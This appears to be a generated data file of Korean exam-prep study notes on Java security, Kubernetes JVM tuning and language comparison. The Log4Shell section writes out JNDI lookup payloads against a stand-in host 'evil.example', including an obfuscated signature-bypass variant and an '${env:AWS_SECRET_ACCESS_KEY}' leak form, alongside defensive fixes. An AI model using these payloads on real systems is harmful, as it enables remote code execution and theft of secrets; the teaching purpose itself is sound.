/* Java 코넬 노트 데이터 (md6) — 생성 파일 */
window.TOPICS = window.TOPICS || [];
window.TOPICS.push(
{
 "id": "md-security",
 "s": "md",
 "area": "생태계·성능·보안",
 "title": "Java 보안: 역직렬화·Log4Shell·보안 코딩",
 "kw": [
  "역직렬화 가젯 체인",
  "ObjectInputFilter(JEP 290·415)",
  "Log4Shell CVE-2021-44228",
  "JNDI lookup",
  "Security Manager 영구 비활성(JEP 486)",
  "PreparedStatement",
  "char[] 비밀번호·SecureRandom",
  "SBOM·의존성 스캐닝"
 ],
 "cues": [
  [
   "Java 역직렬화 취약점의 원리와 \"가젯 체인\"이란?",
   "ObjectInputStream.readObject()는 스트림이 지정한 클래스를 생성하고, 타입 캐스트보다 먼저 그 클래스의 readObject·readResolve 같은 콜백을 실행합니다. 공격자는 클래스패스에 이미 있는 클래스들(예: Commons Collections의 InvokerTransformer)의 콜백을 연쇄시켜 임의 메서드 호출·명령 실행으로 이어지게 하는데, 이 연쇄가 가젯 체인입니다. 문제는 새 코드 주입이 아니라 \"신뢰하지 않는 데이터가 객체 그래프와 실행 흐름을 결정\"하는 데 있습니다."
  ],
  [
   "역직렬화 필터(JEP 290, JEP 415)의 동작과 권장 설정은?",
   "JEP 290(JDK 9, 8u121 등에 백포트)은 ObjectInputFilter로 클래스 이름·배열 크기·그래프 깊이·참조 수·바이트 수를 검사해 ALLOWED/REJECTED를 정합니다. jdk.serialFilter 속성으로 프로세스 전역 필터를, setObjectInputFilter로 스트림별 필터를 겁니다. JEP 415(JDK 17)는 필터 팩토리로 문맥(호출 위치)별 필터를 합성합니다. 권장은 허용 목록(allow-list) + 마지막에 \"!*\" + maxdepth·maxarray 제한이며, 가장 좋은 대응은 신뢰 경계를 넘는 데이터에 Java 직렬화를 쓰지 않는 것입니다."
  ],
  [
   "Log4Shell(CVE-2021-44228)의 공격 원리와 영향 버전, 근본 대응은?",
   "Log4j 2.0-beta9~2.14.1은 로그 메시지 안의 ${...}를 lookup으로 치환했고, ${jndi:ldap://공격자/a}가 로그에 찍히면 JNDI가 원격 LDAP에서 객체(참조·코드베이스)를 받아 원격 코드 실행에 이르렀습니다(CVSS 10.0). User-Agent·폼 입력처럼 \"로그에 남는 모든 입력\"이 공격면이었습니다. 근본 대응은 2.17.1 이상(Java 8 기준)으로 업그레이드이며, formatMsgNoLookups 설정은 공식적으로 불충분한 완화책으로 분류됐습니다. 보조로 JndiLookup 클래스 제거, 아웃바운드(egress) 차단, SBOM으로 영향 범위 파악."
  ],
  [
   "Security Manager는 왜 폐기됐고 무엇으로 대체하나?",
   "JEP 411(JDK 17)이 제거 예정으로 지정하고 JEP 486(JDK 24)이 영구 비활성화했습니다. 코드 출처 기반 권한 모델은 설정이 어렵고 성능 비용이 크며 실제 서버 앱에서 거의 쓰이지 않아 유지 비용만 컸습니다. JDK 24부터 System.setSecurityManager는 UnsupportedOperationException을 던집니다. 대체는 프로세스 밖 격리(컨테이너, seccomp, 최소 권한 서비스 계정, 네트워크 정책)와 모듈 캡슐화, JNI·final 필드 변경 제한 같은 \"무결성 기본값(integrity by default)\" 강화입니다."
  ],
  [
   "SQL 인젝션을 Java에서 막는 방법과 PreparedStatement가 안전한 이유는?",
   "PreparedStatement는 SQL 구조를 먼저 고정하고 ?에 값을 바인딩하므로 입력이 SQL 문법으로 해석되지 않습니다(데이터와 코드 분리). JPA는 JPQL 파라미터 바인딩·Criteria API를 쓰고, 문자열 연결로 쿼리를 만들지 않습니다. 테이블·컬럼 이름처럼 바인딩할 수 없는 부분은 허용 목록으로 검증합니다. 추가로 DB 계정 최소 권한, 오류 메시지 노출 금지."
  ],
  [
   "비밀번호를 String 대신 char[]로 다루고 SecureRandom을 쓰는 이유는?",
   "String은 불변이라 내용을 지울 수 없고, 문자열 풀·힙 덤프에 GC 전까지 남을 수 있습니다. char[]는 사용 직후 Arrays.fill로 지울 수 있어 노출 시간을 줄입니다(JPasswordField·PBEKeySpec도 char[]). java.util.Random은 48비트 선형 합동 생성기라 출력 몇 개로 이후 값을 예측할 수 있어 토큰·세션 ID·솔트에는 SecureRandom을 씁니다. 저장은 PBKDF2·bcrypt·Argon2 같은 느린 KDF + 솔트, 비교는 MessageDigest.isEqual(상수 시간)."
  ]
 ],
 "notes": "## 1. 개념: Java에서 보안 사고가 나는 자리\n- Java는 메모리 안전 언어라 버퍼 오버플로는 드뭅니다. 사고는 **데이터가 코드처럼 해석되는 곳**(역직렬화·로그 lookup·표현식 언어·SQL)과 **의존성**에서 납니다.\n| 사건 | 원인 계층 | 교훈 |\n|---|---|---|\n| Commons Collections 가젯(2015) | Java 직렬화 | 신뢰하지 않는 바이트로 객체를 만들지 말 것 |\n| Log4Shell CVE-2021-44228(2021.12) | 로깅 라이브러리 lookup | 로그 메시지도 입력, 기능 기본값이 공격면 |\n| Text4Shell CVE-2022-42889 | Commons Text 보간 | 같은 패턴(${...} 보간)의 반복 |\n## 2. 역직렬화 취약점과 필터\n- readObject()는 캐스트 **이전에** 스트림이 지정한 클래스의 콜백을 실행 → 클래스패스의 가젯을 엮어 명령 실행.\n- 대응 순서: ① 신뢰 경계 밖 데이터에는 Java 직렬화 금지(JSON+스키마 검증, 다형 타입 자동 해석 끄기) ② 불가피하면 허용 목록 필터 ③ 가젯 라이브러리 패치.\n\n~~~java\nimport java.io.*;\nimport java.util.*;\n\npublic class Main {\n    static final List<String> EFFECTS = new ArrayList<>();\n    static class Gadget implements Serializable {\n        @Serial private static final long serialVersionUID = 1L;\n        final String cmd;\n        Gadget(String cmd) { this.cmd = cmd; }\n        @Serial private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {\n            in.defaultReadObject();\n            EFFECTS.add(\"EXEC \" + cmd);                       // 실제 체인은 Runtime.exec 등으로\n        }\n    }\n    static Object roundTrip(Object o, ObjectInputFilter f) throws Exception {\n        var bos = new ByteArrayOutputStream();\n        try (var out = new ObjectOutputStream(bos)) { out.writeObject(o); }\n        try (var in = new ObjectInputStream(new ByteArrayInputStream(bos.toByteArray()))) {\n            if (f != null) in.setObjectInputFilter(f);\n            return in.readObject();\n        }\n    }\n    public static void main(String[] args) throws Exception {\n        Object r = roundTrip(new Gadget(\"calc\"), null);\n        System.out.println(EFFECTS);                          // → [EXEC calc]\n        var allow = ObjectInputFilter.Config.createFilter(\"maxdepth=5;maxarray=1000;java.base/*;!*\");\n        for (Object o : new Object[]{new Gadget(\"rm\"), new ArrayList<>(List.of(\"a\", \"b\")), new int[5000]}) {\n            try { System.out.println(\"ok \" + roundTrip(o, allow)); }\n            catch (InvalidClassException e) { System.out.println(\"blocked \" + o.getClass().getSimpleName()); }\n        }\n        // → blocked Gadget     (목록 밖)\n        // → ok [a, b]\n        // → blocked int[]      (maxarray 초과)\n        assert EFFECTS.size() == 1 && r instanceof Gadget;    // 거부된 가젯의 콜백은 실행되지 않음\n    }\n}\n~~~\n## 3. Log4Shell 원리와 대응\n~~~text\n공격자 입력 \"${jndi:ldap://evil/a}\" -> log.info(\"UA=\" + ua) -> 메시지 lookup 치환\n  -> JNDI가 evil의 LDAP 응답(Reference/직렬화 객체) 수신 -> 원격 클래스 로딩 또는 로컬 가젯 -> RCE\n  변형: ${${lower:j}ndi:...} 난독화, ${env:AWS_SECRET_ACCESS_KEY} 로 비밀 유출\n~~~\n| CVE | 영향 | 수정 버전(Java 8) |\n|---|---|---|\n| 2021-44228 (CVSS 10.0) | 2.0-beta9~2.14.1 | 2.15.0 |\n| 2021-45046 (9.0) | 2.15.0 불완전 수정 | 2.16.0 |\n| 2021-45105 (5.9) | 재귀 lookup DoS | 2.17.0 |\n| 2021-44832 (6.6) | 설정 변경 시 JDBC Appender | 2.17.1 |\n- JDK 8u191부터 LDAP 원격 코드베이스 신뢰(trustURLCodebase)가 기본 꺼졌지만 로컬 가젯·정보 유출 경로는 남았습니다.\n\n~~~java\nimport java.util.*;\nimport java.util.function.Function;\nimport java.util.regex.*;\n\npublic class Main {\n    static final List<String> OUTBOUND = new ArrayList<>();\n    static final Map<String, Function<String, String>> LOOKUPS = Map.of(\n        \"lower\", String::toLowerCase,\n        \"jndi\", url -> { OUTBOUND.add(url); return \"<remote object>\"; });\n    static final Pattern P = Pattern.compile(\"\\\\$\\\\{([a-z]+):([^${}]*)\\\\}\");   // 가장 안쪽 ${p:k}\n\n    static String vulnerableLog(String s) {                  // 메시지 lookup 재귀 치환(2.14.1 이하 원리)\n        for (Matcher m; (m = P.matcher(s)).find(); )\n            s = s.substring(0, m.start()) + LOOKUPS.get(m.group(1)).apply(m.group(2)) + s.substring(m.end());\n        return \"[INFO] \" + s;\n    }\n    @SuppressWarnings(\"removal\")\n    public static void main(String[] args) {\n        String ua = \"${${lower:J}ndi:${lower:L}dap://evil.example/a}\";\n        System.out.println(ua.contains(\"${jndi:\"));         // → false (시그니처 우회)\n        System.out.println(vulnerableLog(\"UA=\" + ua));      // → [INFO] UA=<remote object>\n        System.out.println(OUTBOUND);                        // → [ldap://evil.example/a]\n        System.out.println(\"[INFO] UA=\" + ua);               // 수정 후: 메시지는 끝까지 데이터\n        // → [INFO] UA=${${lower:J}ndi:${lower:L}dap://evil.example/a}\n        try { System.setSecurityManager(new SecurityManager()); }\n        catch (UnsupportedOperationException e) { System.out.println(e.getMessage()); }\n        // → Setting a Security Manager is not supported   (JDK 24+, JEP 486)\n    }\n}\n~~~\n## 4. Security Manager 종료와 보안 코딩 대응표\n- JEP 411(JDK 17) 제거 예정 → JEP 486(JDK 24) 영구 비활성. 격리는 컨테이너·seccomp·NetworkPolicy로, JVM 안은 모듈 캡슐화·JNI 제한(JEP 472)·final 필드 변경 경고(JEP 500, JDK 26) 같은 무결성 기본값으로.\n| 취약점 | Java 대응 |\n|---|---|\n| SQL 인젝션 | PreparedStatement·JPQL 바인딩, 식별자는 허용 목록 |\n| 경로 조작 | Path.normalize() 후 startsWith(base) 검사 |\n| 비밀 노출 | char[]+Arrays.fill, 로그 마스킹, 비밀은 Secret 저장소 |\n| 약한 난수 | SecureRandom (Random은 예측 가능) |\n| 비밀번호 저장 | PBKDF2WithHmacSHA256·bcrypt·Argon2 + 솔트, MessageDigest.isEqual 비교 |\n| XXE | DocumentBuilderFactory에서 DTD·외부 엔티티 끄기 |\n| 역직렬화 | 직렬화 회피, jdk.serialFilter 허용 목록 |\n- 암호 원리·PQC 일반은 정보보안 노트, JDK 신규 암호 API(ML-KEM JEP 496·ML-DSA JEP 497, JDK 24)는 md-new-apis.\n## 5. 실무 연결·최신 동향\n- 난제는 \"log4j-core가 어디 있나\"였습니다 → SBOM(CycloneDX·SPDX)·CI 의존성 스캐닝(md-build-ecosystem).\n- 플랫폼 팀 관점: 파드 egress 기본 차단만으로도 JNDI 원격 로딩 단계가 끊깁니다.\n- JDK 27에는 TLS 1.3 PQ 하이브리드 키 교환(JEP 527)이 들어왔습니다.\n\n> 기술사 포인트: 역직렬화·Log4Shell을 \"데이터가 코드로 해석되는 신뢰 경계 위반\"이라는 공통 원리로 묶고, 대응을 코드(허용 목록·바인딩)·의존성(SBOM·패치)·인프라(egress·격리) 3계층으로 제시합니다.",
 "sum": "Java 보안 사고는 메모리 오류보다 역직렬화·로그 lookup·SQL처럼 데이터가 코드로 해석되는 지점과 의존성에서 납니다. 역직렬화는 직렬화 회피와 ObjectInputFilter 허용 목록, Log4Shell은 2.17.1 이상 업그레이드와 egress 차단·SBOM이 핵심 대응입니다. Security Manager는 JDK 24에서 영구 비활성화되어 격리는 컨테이너·OS 계층과 무결성 기본값으로 옮겨 갔습니다.",
 "essay": {
  "q": "Java 애플리케이션 보안에 대하여 가. 역직렬화 취약점의 원리와 대응 나. Log4Shell(CVE-2021-44228)의 공격 흐름과 조직 차원의 대응 다. Security Manager 폐기 이후 Java 애플리케이션 격리 전략",
  "intro": "Java는 메모리 안전 언어지만, 신뢰하지 않는 데이터가 객체 생성·lookup·쿼리로 해석되는 지점과 서드파티 의존성이 주요 공격면이다.",
  "body": [
   "역직렬화: readObject 콜백과 가젯 체인 원리, JEP 290·415 필터(허용 목록, maxdepth·maxarray), 직렬화 회피(JSON+스키마)",
   "Log4Shell: 메시지 lookup → JNDI/LDAP → 원격 클래스·가젯 → RCE, 난독화·정보 유출 변형, 영향 버전과 2.17.1 업그레이드, formatMsgNoLookups 불충분",
   "조직 대응: SBOM으로 영향 범위 파악, CI 의존성 스캐닝, egress 차단, WAF는 보조",
   "Security Manager 이후: JEP 411→486, 컨테이너·seccomp·최소 권한·NetworkPolicy, 모듈 캡슐화·JNI 제한 등 무결성 기본값"
  ],
  "concl": "보안은 코드의 입력 처리, 의존성 관리, 인프라 격리를 함께 설계해야 하며, 특히 플랫폼 팀이 SBOM과 egress 기본 차단을 표준으로 제공하는 것이 Log4Shell 이후의 교훈이라고 본다.",
  "kw": [
   "가젯 체인",
   "ObjectInputFilter",
   "허용 목록",
   "JNDI",
   "CVE-2021-44228",
   "2.17.1",
   "SBOM",
   "egress",
   "JEP 486"
  ]
 },
 "rel": [
  "lc-io-serialization",
  "md-build-ecosystem",
  "md-new-apis"
 ]
},
{
 "id": "md-cloud-native",
 "s": "md",
 "area": "생태계·성능·보안",
 "title": "클라우드 네이티브 Java와 쿠버네티스",
 "kw": [
  "컨테이너 인식(UseContainerSupport)",
  "cgroup v2",
  "ActiveProcessorCount",
  "MaxRAMPercentage",
  "requests·limits",
  "OOMKilled(137)",
  "그레이스풀 셧다운",
  "OpenTelemetry Java 에이전트"
 ],
 "cues": [
  [
   "JVM은 컨테이너의 CPU·메모리 한도를 어떻게 인식하나? (버전 이력 포함)",
   "JDK 10(8u191 백포트)부터 UseContainerSupport가 기본 켜져 cgroup의 CPU quota·cpuset과 메모리 한도를 읽어 availableProcessors와 힙 기본값을 계산합니다. cgroup v2는 JDK 15(11.0.16, 8u372 백포트)부터 지원합니다. JDK 19(17.0.5, 11.0.17 백포트)부터는 CPU shares(쿠버네티스 requests.cpu)를 프로세서 수 계산에 쓰지 않고 quota(limits.cpu)와 cpuset만 반영합니다. 강제로 맞추려면 -XX:ActiveProcessorCount=N."
  ],
  [
   "힙 기본값(MaxRAMPercentage 등)은 어떻게 정해지고 쿠버네티스에서 몇 %로 잡나?",
   "명시 -Xmx가 없으면 컨테이너 메모리 한도의 MaxRAMPercentage(기본 25%)가 최대 힙이고, 메모리가 아주 작으면 MinRAMPercentage(기본 50%)가 쓰입니다. 25%는 컨테이너 전용 프로세스에는 너무 보수적이라 보통 60~75%로 올리되, 나머지에 메타스페이스·코드 캐시·스레드 스택·다이렉트 버퍼·GC 자료구조가 들어가야 합니다. 비힙이 큰 앱(Netty, 스레드 많은 앱)은 더 낮게 잡고 NMT(-XX:NativeMemoryTracking)로 실측합니다."
  ],
  [
   "쿠버네티스 requests·limits가 JVM에 각각 어떤 영향을 주나?",
   "① requests.cpu: 스케줄링과 cpu.weight(상대 비중)만 정하고 JDK 19+ JVM의 프로세서 수에는 반영되지 않음 ② limits.cpu: CFS quota → availableProcessors(GC·JIT·ForkJoin 스레드 수 결정), 초과 시 스로틀링으로 지연 급증 ③ requests.memory: 스케줄링 ④ limits.memory: 힙 기본값의 기준, 초과 시 커널 OOM killer가 프로세스를 죽여 exit 137(OOMKilled). 이는 Java의 OutOfMemoryError와 다르며 힙 덤프도 남지 않습니다."
  ],
  [
   "Java 앱의 쿠버네티스 그레이스풀 셧다운은 어떻게 동작하고 무엇을 설정하나?",
   "파드 종료 시 kubelet이 preStop 훅 실행 → SIGTERM 전송 → terminationGracePeriodSeconds(기본 30초) 경과 후 SIGKILL. JVM은 SIGTERM에 셧다운 훅을 실행하므로 readiness를 내리고, 새 요청 수락 중단, 진행 중 요청 완료, 풀·커넥션 정리 순서로 처리합니다. 엔드포인트 제거 전파 지연을 덮으려고 preStop에 짧은 sleep을 넣는 것이 흔합니다. Spring Boot는 3.4부터 그레이스풀 셧다운이 기본 활성이고 단계별 제한은 spring.lifecycle.timeout-per-shutdown-phase로 둡니다."
  ],
  [
   "Spring Boot, Quarkus, Micronaut, Helidon을 클라우드 네이티브 관점에서 비교하면?",
   "Spring Boot는 런타임 리플렉션·프록시 기반 DI와 가장 큰 생태계, AOT 처리와 GraalVM 네이티브 이미지 지원을 더해 왔습니다. Quarkus(Red Hat)는 빌드 시점에 확장 처리를 몰아 시작 시간·메모리를 줄이고 네이티브 이미지를 1급으로 지원합니다. Micronaut는 애너테이션 처리기로 컴파일 시점에 DI·AOP 코드를 생성해 리플렉션을 피합니다. Helidon(Oracle)은 SE(함수형 경량)·MP(MicroProfile) 두 모델을 제공하고 4.x는 가상 스레드 기반 웹 서버를 씁니다. 선택은 팀 숙련도·생태계·시작 시간 요구로 합니다."
  ],
  [
   "JVM 앱 관측을 OpenTelemetry Java 에이전트로 구성하는 방법과 주의점은?",
   "-javaagent:opentelemetry-javaagent.jar를 JVM 옵션(JAVA_TOOL_OPTIONS 등)에 넣으면 바이트코드 계측으로 HTTP·JDBC·메시징 라이브러리의 트레이스·메트릭·로그를 코드 수정 없이 수집하고, OTEL_SERVICE_NAME·OTEL_EXPORTER_OTLP_ENDPOINT 환경 변수로 설정합니다. 주의: 시작 시간과 메모리 증가, 샘플링 비율 설정, 에이전트 버전과 라이브러리 호환성, 고카디널리티 속성. JVM 내부는 JFR·JMX 메트릭을 함께 봅니다."
  ]
 ],
 "notes": "## 1. 개념: 컨테이너 인식 JVM\n| 버전 | 변화 |\n|---|---|\n| JDK 10 (8u191 백포트) | UseContainerSupport 기본 켬, cgroup v1 한도 인식 |\n| JDK 15 (11.0.16·8u372 백포트) | cgroup v2 지원 |\n| JDK 19 (17.0.5·11.0.17 백포트) | CPU shares(requests)를 프로세서 수 계산에서 제외 |\n| JDK 27 (JEP 523) | 모든 환경 G1 기본(이전엔 CPU 2개 미만·메모리 약 1.8GB 미만이면 Serial) |\n## 2. 산정 원리: CPU·메모리·GC\n- CPU: availableProcessors = min(quota÷period 올림, cpuset, 호스트) → GC·JIT 스레드, 공용 ForkJoinPool 크기 결정.\n\n~~~java\nimport java.io.*;\nimport java.nio.file.Path;\nimport java.util.*;\n\npublic class Main {   // 자식 JVM의 에르고노믹스 결과 읽기(MaxRAM = 메모리 한도 흉내)\n    static Map<String, String> flags(List<String> opts) throws Exception {\n        var cmd = new ArrayList<>(List.of(Path.of(System.getProperty(\"java.home\"), \"bin\", \"java\").toString()));\n        cmd.addAll(opts);\n        cmd.addAll(List.of(\"-XX:+PrintFlagsFinal\", \"-version\"));\n        var pb = new ProcessBuilder(cmd).redirectErrorStream(true);\n        pb.environment().remove(\"JAVA_TOOL_OPTIONS\");\n        Process p = pb.start();\n        Map<String, String> m = new HashMap<>();\n        try (var r = new BufferedReader(new InputStreamReader(p.getInputStream()))) {\n            r.lines().map(l -> l.trim().split(\"\\\\s+\")).filter(f -> f.length >= 4 && f[2].equals(\"=\"))\n             .forEach(f -> m.put(f[1], f[3]));\n        }\n        p.waitFor();\n        return m;\n    }\n    public static void main(String[] args) throws Exception {\n        for (String c : new String[]{\"MaxRAM=1g ActiveProcessorCount=2\", \"MaxRAM=1g ActiveProcessorCount=2 MaxRAMPercentage=75\",\n                                     \"MaxRAM=200m ActiveProcessorCount=2\", \"MaxRAM=1g ActiveProcessorCount=1\"}) {\n            var f = flags(Arrays.stream(c.split(\" \")).map(o -> \"-XX:\" + o).toList());\n            String gc = f.get(\"UseG1GC\").equals(\"true\") ? \"G1\" : \"Serial\";\n            System.out.println(c + \" -> heap=\" + (Long.parseLong(f.get(\"MaxHeapSize\")) >> 20) + \"MiB gc=\" + gc);\n        }\n        // → MaxRAM=1g ActiveProcessorCount=2 -> heap=256MiB gc=G1          (기본 25%)\n        // → MaxRAM=1g ActiveProcessorCount=2 MaxRAMPercentage=75 -> heap=768MiB gc=G1\n        // → MaxRAM=200m ActiveProcessorCount=2 -> heap=100MiB gc=G1        (작은 한도: 50%)\n        // → MaxRAM=1g ActiveProcessorCount=1 -> heap=256MiB gc=Serial      (CPU 1개, JDK 25)\n    }\n}\n~~~\n## 3. 쿠버네티스 requests·limits와 힙·스레드 산정\n| 설정 | 커널 | JVM 영향 | 장애 양상 |\n|---|---|---|---|\n| requests.cpu | cpu.weight | 없음(JDK 19+) | 노드 경합 시 비중 |\n| limits.cpu | CFS quota | 프로세서 수 | 스로틀링 → p99 지연·GC 지연 |\n| limits.memory | memory.max | 힙 기본값 기준 | OOMKilled(137), 힙 덤프 없음 |\n- 메모리 ≈ 힙 + 메타스페이스 + 코드 캐시 + 스레드×Xss + 다이렉트 버퍼 + GC 자료구조 + 여유.\n\n~~~java\npublic class Main {\n    public static void main(String[] args) {\n        int limit = 2048, meta = 160, code = 64, stacks = 250, direct = 128;   // MiB(스레드 250×1MiB)\n        for (double pct : new double[]{0.70, 0.60}) {\n            int heap = (int) (limit * pct), nonHeap = meta + code + heap / 20 + stacks + direct; // GC≈힙 5%(가정)\n            System.out.printf(\"%.0f%% heap=%d nonHeap=%d headroom=%d%n\", pct * 100, heap, nonHeap, limit - heap - nonHeap);\n        }\n        // → 70% heap=1433 nonHeap=673 headroom=-58   (OOMKilled 위험)\n        // → 60% heap=1228 nonHeap=663 headroom=157\n        System.out.println(\"L=\" + Math.round(400 * 0.150) + \", pool=\" + 2 * (1 + 135 / 15));\n        // → L=60, pool=20   (리틀: 400req/s×0.15s, 풀≈2코어×(1+135÷15))\n    }\n}\n~~~\n## 4. 시작 시간·프레임워크 선택지\n- 시작 최적화: AppCDS·AOT 캐시(JEP 483·514·515), CRaC, 네이티브 이미지 — 상세는 jv-aot-startup.\n| 프레임워크 | DI 방식 | 특징 |\n|---|---|---|\n| Spring Boot | 런타임 리플렉션·프록시(+AOT) | 최대 생태계, 3.4부터 그레이스풀 셧다운 기본 |\n| Quarkus | 빌드 시점 확장 처리 | 네이티브 이미지 1급 |\n| Micronaut | 컴파일 시점 코드 생성 | 리플렉션 최소화 |\n| Helidon | SE(경량)·MP(MicroProfile) | 4.x 가상 스레드 기반 웹 서버 |\n## 5. 헬스 체크·그레이스풀 셧다운\n- liveness는 재시작 필요 여부(외부 의존성 넣지 말 것), readiness는 트래픽 수용 여부, startup은 느린 워밍업 보호.\n\n~~~java\nimport java.io.*;\nimport java.nio.file.*;\n\npublic class Main {   // SIGTERM → 셧다운 훅 (grace 30초 뒤 SIGKILL)\n    public static void main(String[] args) throws Exception {\n        Path dir = Files.createTempDirectory(\"pod\");\n        Files.writeString(dir.resolve(\"App.java\"), \"\"\"\n            public class App {\n                public static void main(String[] a) throws Exception {\n                    Runtime.getRuntime().addShutdownHook(new Thread(() ->\n                        System.out.println(\"SIGTERM: drain, close pools\")));\n                    System.out.println(\"ready\");\n                    Thread.sleep(60_000);\n                }\n            }\n            \"\"\");\n        var pb = new ProcessBuilder(Path.of(System.getProperty(\"java.home\"), \"bin\", \"java\").toString(), \"App.java\")\n            .directory(dir.toFile()).redirectErrorStream(true);\n        pb.environment().remove(\"JAVA_TOOL_OPTIONS\");\n        Process p = pb.start();\n        var r = new BufferedReader(new InputStreamReader(p.getInputStream()));\n        System.out.println(r.readLine());                  // → ready\n        p.toHandle().destroy();                            // SIGTERM\n        System.out.println(r.readLine());                  // → SIGTERM: drain, close pools\n        System.out.println(\"exit=\" + p.waitFor());        // → exit=143 (128+15)\n    }\n}\n~~~\n## 6. 관측·실무 연결\n- OpenTelemetry Java 에이전트(-javaagent, OTEL_* 환경 변수)로 트레이스, JVM 내부는 JFR·JMX 메트릭.\n- 장애 패턴: ① 호스트 코어 수만큼 스레드 풀 → 스로틀링 ② 힙 75%+다이렉트 버퍼 → OOMKilled ③ 셸 래퍼가 SIGTERM 미전달 → exec java.\n\n> 기술사 포인트: 컨테이너 한도 → JVM 에르고노믹스(CPU 수·힙·GC) → requests·limits → 비힙 포함 메모리 산정 → 셧다운·관측 순으로 연결하고 계산 예를 넣으면 실무 깊이가 드러납니다.",
 "sum": "JVM은 JDK 10부터 컨테이너 한도를 인식해 CPU 수와 힙 기본값(MaxRAMPercentage 25%)을 정하고, JDK 19부터 requests.cpu(shares)는 반영하지 않습니다. 쿠버네티스에서는 limits 기준으로 힙을 60~75% 범위에서 잡되 비힙(메타스페이스·스택·다이렉트 버퍼)을 산정해 OOMKilled를 피해야 합니다. SIGTERM 셧다운 훅·프로브·OpenTelemetry 에이전트로 그레이스풀 종료와 관측을 갖춥니다.",
 "essay": {
  "q": "쿠버네티스 환경에서 Java 애플리케이션 운영에 대하여 가. 컨테이너 인식 JVM의 CPU·메모리 산정 원리 나. requests·limits 설정과 힙·비힙 메모리 산정 방법(계산 예 포함) 다. 그레이스풀 셧다운과 관측 구성 방안",
  "intro": "컨테이너는 JVM이 보는 자원을 cgroup 한도로 제한하므로, JVM 에르고노믹스와 쿠버네티스 자원 설정을 함께 설계해야 지연·OOMKilled를 막을 수 있다.",
  "body": [
   "컨테이너 인식: UseContainerSupport(JDK 10), cgroup v2(JDK 15), shares 제외(JDK 19), ActiveProcessorCount, MaxRAMPercentage 25%·MinRAMPercentage 50%, GC 자동 선택과 JEP 523",
   "requests·limits: cpu.weight·CFS quota·memory.max 매핑, 스로틀링, exit 137과 OutOfMemoryError 구분",
   "메모리 산정: 힙 + 메타스페이스 + 코드 캐시 + 스레드×Xss + 다이렉트 버퍼 + GC 자료구조, 2Gi 예에서 70%와 60% 비교, NMT 실측",
   "셧다운·관측: preStop·SIGTERM·셧다운 훅·terminationGracePeriodSeconds, liveness·readiness·startup 프로브, OpenTelemetry 에이전트·JFR"
  ],
  "concl": "힙 비율 하나를 정하는 문제가 아니라 비힙까지 포함한 메모리 예산과 CPU limit에 맞춘 스레드 설계를 플랫폼 표준(베이스 이미지·JVM 옵션 템플릿)으로 제공하는 것이 바람직하다고 본다.",
  "kw": [
   "UseContainerSupport",
   "cgroup v2",
   "ActiveProcessorCount",
   "MaxRAMPercentage",
   "limits",
   "OOMKilled",
   "SIGTERM",
   "readiness",
   "OpenTelemetry"
  ]
 },
 "rel": [
  "jv-aot-startup",
  "jv-gc-tuning",
  "jv-monitoring"
 ]
},
{
 "id": "md-lang-compare",
 "s": "md",
 "area": "생태계·성능·보안",
 "title": "Java와 다른 언어 비교: Kotlin·Go·Python·Rust",
 "kw": [
  "JVM 언어 상호운용",
  "null 안전성",
  "코루틴 vs 가상 스레드",
  "고루틴·채널(CSP)",
  "GC vs 소유권(ownership)",
  "단일 바이너리 배포",
  "대수적 데이터 타입",
  "언어 선택 기준"
 ],
 "cues": [
  [
   "Kotlin·Scala가 Java와 상호운용되는 원리와 주의점은?",
   "둘 다 JVM 바이트코드로 컴파일되므로 같은 클래스 로더·힙·GC 위에서 서로의 클래스를 직접 호출합니다(래퍼 비용 없음). 주의점: ① Kotlin은 Java 반환값을 null 여부를 모르는 플랫폼 타입으로 다뤄 NPE가 경계에서 생김 → Java 쪽에 @Nullable/@NonNull 애너테이션 ② Kotlin 기본 인자·companion 객체는 @JvmOverloads·@JvmStatic 없이는 Java에서 어색함 ③ Kotlin에는 checked 예외가 없어 Java 호출자를 위해 @Throws 필요 ④ Scala는 컬렉션·implicit 체계가 달라 변환 계층이 필요."
  ],
  [
   "Java와 Kotlin의 null 처리 방식 차이는?",
   "Kotlin은 String과 String?를 타입으로 구분해 컴파일러가 null 가능성을 추적하고 ?.(안전 호출)·?:(엘비스)·!!로 처리합니다. Java는 타입에 null 정보가 없어 런타임 NPE로 드러나며 Optional(반환값 전용), 애너테이션 + 정적 분석, JEP 358 helpful NPE 메시지로 보완합니다. Rust는 null이 없고 Option<T>를 match로 반드시 처리하게 해 이 범주 오류를 컴파일 단계에서 제거합니다."
  ],
  [
   "Java 가상 스레드와 Kotlin 코루틴, Go 고루틴을 비교하면?",
   "셋 다 적은 OS 스레드 위에 많은 경량 실행 단위를 올리는 M:N 방식입니다. Go 고루틴은 런타임 스케줄러와 작은 초기 스택(2KB에서 시작해 증가), 채널(CSP)이 언어에 내장돼 있습니다. Kotlin 코루틴은 suspend 함수를 컴파일러가 상태 기계로 바꾸는 스택리스 방식이라 함수 색칠(suspend 전파)이 필요하지만 구조적 동시성·취소가 성숙했습니다. Java 가상 스레드(JDK 21)는 기존 블로킹 API와 Thread 모델을 그대로 쓰며 JVM이 스택을 힙에 저장·복원해 함수 색칠이 없습니다."
  ],
  [
   "Java(GC)와 Rust(소유권)의 메모리 관리 방식과 트레이드오프는?",
   "Java는 추적 GC가 도달 불가능한 객체를 회수해 개발 생산성이 높고 메모리 안전을 보장하지만, 힙 여유 공간(보통 실사용의 수 배)·GC 스레드 CPU·일시 정지 지연 비용이 있습니다. Rust는 소유권·빌림 검사기가 컴파일 시점에 수명을 검증하고 스코프 끝에서 Drop으로 결정적으로 해제해 GC 없이 메모리 안전과 예측 가능한 지연을 얻지만, 학습 곡선과 컴파일 시간이 큽니다. 둘 다 메모리 안전 언어로 분류됩니다."
  ],
  [
   "Java와 Go를 서비스 개발·배포 관점에서 비교하면?",
   "Go: 정적 링크된 단일 바이너리, 빠른 시작과 작은 메모리, 언어 내장 동시성, 단순한 문법(제네릭은 1.18부터), 표준 라이브러리 중심 → 인프라 도구·CLI·사이드카(쿠버네티스·Docker 생태계)에 강함. Java: JIT로 장시간 실행 시 최고 처리량, 성숙한 GC 선택지와 관측 도구(JFR), 방대한 엔터프라이즈 생태계(Spring 등) → 복잡한 비즈니스 도메인에 강함. Java의 시작·메모리 약점은 AOT 캐시·네이티브 이미지로 줄이는 중입니다."
  ],
  [
   "기술사 답안에서 언어 선택 근거를 제시하는 기준은?",
